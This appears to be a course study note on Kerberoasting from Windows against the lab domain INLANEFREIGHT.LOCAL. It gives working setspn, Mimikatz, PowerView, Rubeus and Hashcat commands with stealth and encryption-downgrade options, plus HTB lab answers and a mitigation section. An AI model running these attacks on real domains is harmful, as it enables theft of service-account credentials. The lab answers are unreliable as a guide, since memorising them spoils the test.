---
tags:
  - cpts
  - active-directory
  - kerberoasting
  - windows
  - rubeus
  - powerview
  - post-exploitation
date: "2026-08-14"
status: complete
difficulty: intermediate
---

# 🍖 Kerberoasting - from Windows

> [!ABSTRACT] Overview
> Kerberoasting from Windows provides multiple approaches ranging from manual techniques using built-in tools to automated methods with specialized frameworks. Windows-based Kerberoasting offers advantages including native tool integration, direct memory manipulation capabilities, and access to powerful enumeration frameworks like PowerView and Rubeus. Understanding both manual and automated approaches ensures versatility across different engagement scenarios and defensive controls.

> [!ATTENTION] Windows vs Linux Kerberoasting
> - **Native Integration**: Direct access to Windows AD tools and PowerShell frameworks.
> - **Memory Manipulation**: Ability to extract tickets directly from LSASS memory.
> - **Tool Diversity**: Multiple approaches from manual to fully automated.
> - **Stealth Options**: Built-in tools blend with legitimate administrative activity.
> - **Advanced Features**: Encryption type manipulation and ticket caching capabilities.

> [!CHECK] Attack Scenarios
> - **Domain-joined Windows host**: Authenticated as domain user.
> - **Windows attack host**: Non-domain joined with domain credentials.
> - **Compromised workstation**: Local admin or SYSTEM privileges.
> - **Administrative access**: Domain admin performing "legitimate" activities.
> - **Restricted environments**: When external tools are blocked or monitored.

---

## 🔧 Semi-Manual Kerberoasting Method

### Phase 1: SPN Enumeration with setspn.exe

> [!EXAMPLE] Enumerating SPNs
> ```cmd
> # Enumerate all SPNs in the domain
> setspn.exe -Q */*
> 
> # Target specific service types
> setspn.exe -Q */MSSQL*
> setspn.exe -Q */HTTP*
> setspn.exe -Q */LDAP*
> 
> # Enumerate SPNs for specific domain
> setspn.exe -T INLANEFREIGHT.LOCAL -Q */*
> ```

> [!QUOTE] Example SPN Enumeration Output
> ```cmd
> C:\htb> setspn.exe -Q */*
> 
> Checking domain DC=INLANEFREIGHT,DC=LOCAL
> CN=ACADEMY-EA-DC01,OU=Domain Controllers,DC=INLANEFREIGHT,DC=LOCAL
>         exchangeAB/ACADEMY-EA-DC01
>         TERMSRV/ACADEMY-EA-DC01
>         ldap/ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL/ForestDnsZones.INLANEFREIGHT.LOCAL
> 
> CN=BACKUPAGENT,OU=Service Accounts,OU=Corp,DC=INLANEFREIGHT,DC=LOCAL
>         backupjob/veam001.inlanefreight.local
> CN=sqldev,OU=Service Accounts,OU=Corp,DC=INLANEFREIGHT,DC=LOCAL
>         MSSQLSvc/DEV-PRE-SQL.inlanefreight.local:1433
> ```

### Phase 2: Manual TGS Ticket Request via PowerShell

> [!EXAMPLE] Requesting Tickets via .NET
> ```powershell
> # Load the required .NET framework class
> Add-Type -AssemblyName System.IdentityModel
> 
> # Request TGS ticket for specific SPN (loads into memory)
> New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/SQL01.inlanefreight.local:1433"
> 
> # Request tickets for all SPNs (automated approach)
> setspn.exe -T INLANEFREIGHT.LOCAL -Q */* | Select-String '^CN' -Context 0,1 | % { New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList $_.Context.PostContext[0].Trim() }
> ```

> [!INFO] Understanding the PowerShell Commands
> - **`Add-Type -AssemblyName System.IdentityModel`**: Loads .NET framework class for security tokens.
> - **`System.IdentityModel.Tokens.KerberosRequestorSecurityToken`**: Creates Kerberos TGS ticket requests.
> - **`-ArgumentList`**: Specifies the target SPN for ticket request.
> - **Tickets loaded into memory**: Available for extraction with Mimikatz.

> [!QUOTE] Example TGS Ticket Request Output
> ```powershell
> PS C:\htb> New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/DEV-PRE-SQL.inlanefreight.local:1433"
> 
> Id                   : uuid-67a2100c-150f-477c-a28a-19f6cfed4e90-2
> SecurityKeys         : {System.IdentityModel.Tokens.InMemorySymmetricSecurityKey}
> ValidFrom            : 2/24/2022 11:36:22 PM
> ValidTo              : 2/25/2022 8:55:25 AM
> ServicePrincipalName : MSSQLSvc/DEV-PRE-SQL.inlanefreight.local:1433
> SecurityKey          : System.IdentityModel.Tokens.InMemorySymmetricSecurityKey
> ```

### Phase 3: Ticket Extraction with Mimikatz

> [!EXAMPLE] Extracting Tickets from Memory
> ```cmd
> # Start Mimikatz
> mimikatz.exe
> 
> # Enable base64 output for easier handling
> mimikatz # base64 /out:true
> 
> # Extract and export all Kerberos tickets from memory
> mimikatz # kerberos::list /export
> ```

> [!QUOTE] Example Mimikatz Extraction
> ```cmd
> mimikatz # base64 /out:true
> isBase64InterceptInput  is false
> isBase64InterceptOutput is true
> 
> mimikatz # kerberos::list /export
> 
> [00000002] - 0x00000017 - rc4_hmac_nt      
>    Start/End/MaxRenew: 2/24/2022 3:36:22 PM ; 2/25/2022 12:55:25 AM ; 3/3/2022 2:55:25 PM
>    Server Name       : MSSQLSvc/DEV-PRE-SQL.inlanefreight.local:1433 @ INLANEFREIGHT.LOCAL
>    Client Name       : htb-student @ INLANEFREIGHT.LOCAL
>    Flags 40a10000    : name_canonicalize ; pre_authent ; renewable ; forwardable ; 
> 
> ====================
> Base64 of file : 2-40a10000-htb-student@MSSQLSvc~DEV-PRE-SQL.inlanefreight.local~1433-INLANEFREIGHT.LOCAL.kirbi
> ====================
> doIGPzCCBjugAwIBBaEDAgEWooIFKDCCBSRhggUgMIIFHKADAgEFoRUbE0lOTEFO...
> ```

### Phase 4: Ticket Processing for Hashcat

> [!EXAMPLE] Converting .kirbi to Hashcat Format
> ```bash
> # Remove newlines and whitespace from base64 blob
> echo "<base64 blob>" | tr -d \\n
> 
> # Save cleaned base64 to file and decode
> cat encoded_file | base64 -d > sqldev.kirbi
> 
> # Convert kirbi to john format
> python2.7 kirbi2john.py sqldev.kirbi
> 
> # Modify for Hashcat compatibility
> sed 's/\$krb5tgs\$\(.*\):\(.*\)/\$krb5tgs\$23\$\*\1\*\$\2/' crack_file > sqldev_tgs_hashcat
> 
> # Verify hash format
> cat sqldev_tgs_hashcat
> ```

### Phase 5: Offline Cracking

> [!EXAMPLE] Cracking with Hashcat
> ```bash
> # Crack with Hashcat (mode 13100 for Kerberos 5 TGS-REP)
> hashcat -m 13100 sqldev_tgs_hashcat /usr/share/wordlists/rockyou.txt
> 
> # Result: Password cracked as "database!"
> ```

---

## ⚡ Automated PowerView Method

> [!EXAMPLE] SPN Enumeration with PowerView
> ```powershell
> # Import PowerView module
> Import-Module .\PowerView.ps1
> 
> # Enumerate all users with SPNs
> Get-DomainUser * -spn | select samaccountname
> 
> # Get detailed SPN information
> Get-DomainUser * -spn | select samaccountname,serviceprincipalname,memberof
> ```

> [!EXAMPLE] Targeted Ticket Extraction
> ```powershell
> # Target specific user and get ticket in Hashcat format
> Get-DomainUser -Identity sqldev | Get-DomainSPNTicket -Format Hashcat
> 
> # Export all tickets to CSV file
> Get-DomainUser * -SPN | Get-DomainSPNTicket -Format Hashcat | Export-Csv .\ilfreight_tgs.csv -NoTypeInformation
> ```

---

## 🚀 Rubeus: The Ultimate Kerberoasting Tool

> [!INFO] Rubeus Overview and Capabilities
> Rubeus is the premier C# tool for Kerberos abuse. Key functions include basic Kerberoasting with various filters, output formatting, encryption type manipulation, statistical analysis, advanced LDAP filtering, and timing controls for stealth.

> [!EXAMPLE] Statistical Analysis with Rubeus
> ```cmd
> # Gather statistics without requesting tickets
> .\Rubeus.exe kerberoast /stats
> 
> # Analyze encryption types and password ages
> .\Rubeus.exe kerberoast /stats /nowrap
> ```

> [!EXAMPLE] Targeted High-Value Account Extraction
> ```cmd
> # Target accounts with admincount=1 (high-privilege accounts)
> .\Rubeus.exe kerberoast /ldapfilter:'admincount=1' /nowrap
> 
> # Target accounts with passwords set in specific date range
> .\Rubeus.exe kerberoast /pwdsetafter:01-31-2005 /pwdsetbefore:03-29-2010 /resultlimit:5 /nowrap
> 
> # Target specific organizational unit
> .\Rubeus.exe kerberoast /ou:"OU=Service Accounts,OU=Corp,DC=INLANEFREIGHT,DC=LOCAL" /nowrap
> 
> # Save tickets to file
> .\Rubeus.exe kerberoast /outfile:tickets.txt /nowrap
> ```

> [!EXAMPLE] Advanced Rubeus Features (Stealth & OpSec)
> ```cmd
> # OPSEC-conscious Kerberoasting (filters AES-enabled accounts to avoid noise)
> .\Rubeus.exe kerberoast /rc4opsec /nowrap
> 
> # Kerberoasting with timing controls (stealth)
> .\Rubeus.exe kerberoast /delay:5000 /jitter:30 /nowrap
> 
> # Force RC4 encryption using tgtdeleg technique
> .\Rubeus.exe kerberoast /tgtdeleg /nowrap
> 
> # AES Kerberoasting (when RC4 is disabled)
> .\Rubeus.exe kerberoast /aes /nowrap
> 
> # Use alternate credentials
> .\Rubeus.exe kerberoast /creduser:DOMAIN.FQDN\USER /credpassword:PASSWORD /nowrap
> ```

---

## 🔐 Encryption Types Analysis

> [!CHECK] Understanding Kerberos Encryption Types
> | **Type** | **Encryption** | **Hashcat Mode** | **Cracking Difficulty** | **Hash Format** |
> |---|---|---|---|---|
> | **23** | RC4_HMAC_MD5 | 13100 | Easy/Fast | `$krb5tgs$23$*` |
> | **17** | AES128_CTS_HMAC_SHA1_96 | 19600 | Hard/Slow | `$krb5tgs$17$*` |
> | **18** | AES256_CTS_HMAC_SHA1_96 | 19700 | Very Hard/Very Slow | `$krb5tgs$18$*` |

> [!ATTENTION] RC4 vs AES Performance Comparison
> **RC4 Cracking Example (Fast):**
> ```bash
> hashcat -m 13100 rc4_ticket.txt /usr/share/wordlists/rockyou.txt
> # Result: 4 seconds on CPU. Speed: 693.3 kH/s
> ```
> 
> **AES256 Cracking Example (Slow):**
> ```bash
> hashcat -m 19700 aes_ticket.txt /usr/share/wordlists/rockyou.txt
> # Result: 4 minutes 36 seconds on CPU. Speed: 10114 H/s
> ```

> [!EXAMPLE] Encryption Type Downgrade Attack
> ```cmd
> # Check current encryption support
> Get-DomainUser testspn -Properties msds-supportedencryptiontypes
> 
> # Values meaning:
> # 0  = RC4_HMAC_MD5 (default)
> # 24 = AES128_CTS_HMAC_SHA1_96, AES256_CTS_HMAC_SHA1_96
> 
> # Force RC4 tickets even for AES-enabled accounts (Server 2016 and earlier)
> .\Rubeus.exe kerberoast /user:testspn /tgtdeleg /nowrap
> 
> # Note: This downgrade does NOT work on Windows Server 2019 DCs
> ```

---

## 🎯 HTB Academy Lab Solutions

> [!SUCCESS] Question 1: Service Account Name
> **Question:** "What is the name of the service account with the SPN 'vmware/inlanefreight.local'?"
> 
> **Solution Process:**
> ```powershell
> # Method 1: Direct SPN search with pattern matching (RECOMMENDED)
> setspn.exe -Q */* | Select-String -Pattern "vmware/inlanefreight.local" -Context 1
> 
> # Method 2: Basic setspn search
> setspn.exe -Q vmware/inlanefreight.local
> 
> # Method 3: Using PowerView
> Import-Module .\PowerView.ps1
> Get-DomainUser * -spn | Where-Object {$_.serviceprincipalname -like "*vmware*"}
> ```
> **Actual Lab Output:**
> ```powershell
> PS C:\Windows\system32> .\setspn.exe -Q */* | Select-String -Pattern "vmware/inlanefreight.local" -Context 1
> 
>   CN=svc_vmwaresso,CN=Users,DC=INLANEFREIGHT,DC=LOCAL
> >       vmware/inlanefreight.local
> ```
> **✅ Answer:** `svc_vmwaresso`

> [!SUCCESS] Question 2: Crack the Password
> **Question:** "Crack the password for this account and submit it as your answer."
> 
> **Step 1 & 2: Extract Ticket with Rubeus**
> ```powershell
> cd C:\Tools\
> .\Rubeus.exe kerberoast /user:svc_vmwaresso /nowrap
> ```
> 
> **Step 3: Save Hash and Crack on Attack Machine**
> ```bash
> # Save the hash to a file (copy from Rubeus output)
> echo '$krb5tgs$23$*svc_vmwaresso$INLANEFREIGHT.LOCAL$vmware/inlanefreight.local@INLANEFREIGHT.LOCAL*$6F5B30F5AEF2CC451EF05F858D22A0C7$...' > hash.txt
> 
> # Crack with Hashcat (mode 13100 for Kerberos 5 TGS-REP)
> sudo hashcat -m 13100 -w 3 -O hash.txt /usr/share/wordlists/rockyou.txt
> ```
> **Actual Hashcat Cracking Results:**
> ```bash
> $krb5tgs$23$*svc_vmwaresso$INLANEFREIGHT.LOCAL$vmware/inlanefreight.local@INLANEFREIGHT.LOCAL*$6f5b30f5aef2cc451ef05f858d22a0c7$...:Virtual01
> 
> Session..........: hashcat
> Status...........: Cracked
> ```
> **✅ Answer:** `Virtual01`

---

## 🔧 Advanced Windows Kerberoasting Techniques

> [!EXAMPLE] Stealth Considerations & LDAP Filters
> ```cmd
> # Use built-in tools to blend in
> setspn.exe -Q */* > spn_enum.txt
> 
> # PowerShell native approach (no external tools)
> Add-Type -AssemblyName System.IdentityModel
> [System.IdentityModel.Tokens.KerberosRequestorSecurityToken]::new("TARGET_SPN")
> 
> # High-privilege accounts
> .\Rubeus.exe kerberoast /ldapfilter:'admincount=1' /nowrap
> 
> # Accounts with passwords set long ago
> .\Rubeus.exe kerberoast /pwdsetbefore:01-01-2020 /nowrap
> 
> # Combine multiple conditions
> .\Rubeus.exe kerberoast /ldapfilter:'(&(admincount=1)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))' /nowrap
> ```

---

## 🛡️ Mitigation and Detection

> [!CHECK] Defensive Measures
> - **Managed Service Accounts (MSA/gMSA)**: Use accounts with automatically rotated complex passwords.
> - **Strong Passwords**: 25+ character passphrases for service accounts.
> - **Regular Rotation**: Frequent password changes for service accounts.
> - **Minimal Privileges**: Service accounts should not have unnecessary elevated rights.
> - **Remove RC4**: Disable RC4 encryption (test carefully for compatibility).

> [!EXAMPLE] Detection Strategies & Group Policy
> **Event IDs to monitor:**
> - **4769**: A Kerberos service ticket was requested.
> - **4770**: A Kerberos service ticket was renewed.
> 
> **Detection criteria:**
> - Large numbers of 4769 events from single account.
> - Requests for RC4 tickets (encryption type 0x17).
> - Unusual service ticket requests outside business hours.
> 
> **Disable RC4 via GPO:**
> `Computer Configuration > Policies > Windows Settings > Security Settings > Local Policies > Security Options > Network security: Configure encryption types allowed for Kerberos` (Remove RC4_HMAC_MD5).

---

## ⚡ Quick Reference Commands

> [!EXAMPLE] Essential Windows Kerberoasting Workflow
> ```cmd
> # 1. Enumerate SPNs
> setspn.exe -Q */*
> 
> # 2. PowerView enumeration
> Get-DomainUser * -spn | select samaccountname,serviceprincipalname
> 
> # 3. Rubeus statistics
> .\Rubeus.exe kerberoast /stats
> 
> # 4. Target high-value accounts
> .\Rubeus.exe kerberoast /ldapfilter:'admincount=1' /nowrap
> 
> # 5. Extract specific tickets
> .\Rubeus.exe kerberoast /user:TARGET_USER /nowrap
> 
> # 6. Save all tickets
> .\Rubeus.exe kerberoast /outfile:tickets.txt /nowrap
> ```

> [!CHECK] Tool Comparison Matrix
> | **Method** | **Stealth** | **Speed** | **Features** | **Requirements** |
> |---|---|---|---|---|
> | **setspn + PS + Mimikatz** | High | Slow | Manual control | Built-in tools |
> | **PowerView** | Medium | Fast | Good filtering | PowerShell module |
> | **Rubeus** | Low | Very Fast | Extensive features | External binary |

---

## 🔑 Key Takeaways

> [!TLDR] Summary & Strategic Considerations
> **Windows Kerberoasting Advantages:**
> - **Multiple Approaches**: From manual to fully automated.
> - **Native Tool Integration**: Built-in Windows tools for stealth.
> - **Advanced Filtering**: Sophisticated targeting capabilities.
> - **Encryption Control**: Ability to manipulate ticket encryption types.
> 
> **Strategic Considerations:**
> - **Encryption Types**: RC4 vs AES dramatically affects cracking time (4 secs vs 4+ mins).
> - **Target Prioritization**: Focus on `admincount=1` and Domain Admin group members.
> - **Stealth vs Speed**: Balance tool choice with detection risk.
> - **Environmental Factors**: Windows Server 2019+ blocks encryption downgrade attacks (`/tgtdeleg`).
> 
> *Windows-based Kerberoasting provides the most comprehensive and feature-rich approach to this attack, offering everything from stealthy manual techniques to powerful automated frameworks that can extract and process tickets at scale.*